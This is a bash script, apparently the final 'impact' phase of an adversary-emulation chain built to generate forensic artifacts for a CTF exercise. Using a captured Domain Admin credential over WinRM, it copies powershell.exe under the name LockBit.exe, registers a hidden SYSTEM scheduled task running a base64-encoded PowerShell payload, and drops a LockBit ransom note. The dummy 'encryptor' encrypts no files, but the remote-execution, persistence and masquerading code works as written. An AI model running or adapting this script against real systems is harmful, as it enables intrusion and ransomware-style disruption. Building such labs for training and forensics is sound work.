#!/bin/bash
#
# Phase 9 - Impact (MITRE TA0040: T1486 data encrypted for impact, T1053.005 scheduled task,
# T1036.003 rename system utility)
#
# Last step of the chain (2026-12-02): with the Domain Admin credential, over WinRM on srv01
# (the file server), the operator deploys the "LockBit 3.0" encryptor and leaves the ransom
# note. Before 2026-12-02 both were laid by the provisioning playbook (pyrctf2026.yml), i.e.
# hours BEFORE the intrusion once the attack got spread out: now they come from the attacker.
#   1. stage the encryptor: a renamed powershell.exe -> C:\Windows\Temp\LockBit.exe;
#   2. persist + run it as SYSTEM through a scheduled task SystemMaintenanceHost (at startup,
#      no time limit) whose action is an -EncodedCommand. The process draws three values at
#      start that stay ONLY in RAM (Q12, read in Volweb on the admin's RAM capture):
#        mutex Global\LB3-<8 hex> (mutantscan), env LB3_PASS=<16 hex> (envars),
#        UDP listen port 40000-59999 (netscan);
#   3. drop the ransom note C:\Users\Public\Desktop\LockBit_Restore-My-Files.txt (Q8: company
#      ID, read through Velociraptor).
# The values change at every run: re-capture the RAM after the attack and re-read the Q12 flag
# (ctfd/12-analyse-memoire/README.md).
#
# Env (from run.sh): WEB_IP, DOMAIN, OUT. DA cred from $OUT/da_cred.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

TARGET="${WEB_IP:-${WEB_HOST:-}}"
if [ -z "$TARGET" ]; then
    err "no target (WEB_IP/WEB_HOST unset)"
    exit 1
fi
if [ -f "$OUT/da_cred" ]; then
    DA_USER="$(cut -d: -f1 "$OUT/da_cred")"
    DA_PASS="$(cut -d: -f2- "$OUT/da_cred")"
fi
DA_USER="${DA_USER:-christophe}"
DA_PASS="${DA_PASS:-}"
DOMAIN="${DOMAIN:-eisti.pyr}"

enc() { iconv -f UTF-8 -t UTF-16LE | base64 -w0; }

# The encryptor's body (runs inside LockBit.exe).
LOCKER_ENC="$(enc <<'PS'
$r = [guid]::NewGuid().ToString('N').ToUpper()
$m = New-Object System.Threading.Mutex($false, ('Global\LB3-' + $r.Substring(0, 8)))
[Environment]::SetEnvironmentVariable('LB3_PASS', $r.Substring(8, 16).ToLower(), 'Process')
$u = New-Object System.Net.Sockets.UdpClient((40000 + (Get-Random -Maximum 20000)))
$r = $null
while ($true) { Start-Sleep -Seconds 3600 }
PS
)"

# Operator commands on srv01 (sent encoded: no quoting fights with nxc -X).
DEPLOY_ENC="$(enc <<PS
Copy-Item 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'C:\Windows\Temp\LockBit.exe' -Force
\$a = New-ScheduledTaskAction -Execute 'C:\Windows\Temp\LockBit.exe' -Argument '-NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand ${LOCKER_ENC}'
\$t = New-ScheduledTaskTrigger -AtStartup
\$p = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
\$s = New-ScheduledTaskSettingsSet -ExecutionTimeLimit ([TimeSpan]::Zero) -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
Register-ScheduledTask -TaskName 'SystemMaintenanceHost' -Description 'System maintenance host' -Action \$a -Trigger \$t -Principal \$p -Settings \$s -Force | Out-Null
Start-ScheduledTask -TaskName 'SystemMaintenanceHost'
Start-Sleep -Seconds 5
Get-Process -Name LockBit | Select-Object Id, ProcessName, StartTime | Format-List
PS
)"

NOTE_ENC="$(enc <<'PS'
$n = @'
!!! YOUR FILES HAVE BEEN ENCRYPTED BY LockBit 3.0 !!!
All your important documents, databases and backups are locked.
To recover them, contact us with your company ID: EISTI-7F3A.
Do not rename or move the encrypted files.
-- LockBit Ransomware Team
'@
Set-Content -LiteralPath 'C:\Users\Public\Desktop\LockBit_Restore-My-Files.txt' -Value $n -Encoding ASCII
Get-Item 'C:\Users\Public\Desktop\LockBit_Restore-My-Files.txt' | Select-Object FullName, Length | Format-List
PS
)"

ps_enc() { echo "\$c=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('$1')); Invoke-Expression \$c"; }

step "deploying the LockBit encryptor on $TARGET (WinRM, scheduled task as SYSTEM)"
run nxc winrm "$TARGET" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -X "$(ps_enc "$DEPLOY_ENC")" | tee "$OUT/impact_deploy.txt"

sleep "$(( 60 + RANDOM % 120 ))"

step "dropping the ransom note on $TARGET"
run nxc winrm "$TARGET" -u "$DA_USER" -p "$DA_PASS" -d "$DOMAIN" \
    -X "$(ps_enc "$NOTE_ENC")" | tee "$OUT/impact_note.txt"

if grep -q "LockBit" "$OUT/impact_deploy.txt" && grep -q "Restore-My-Files" "$OUT/impact_note.txt"; then
    log "impact complete: LockBit.exe running and ransom note dropped on $TARGET"
else
    err "impact: LockBit process or ransom note not confirmed (see $OUT/impact_*.txt)"
    exit 1
fi
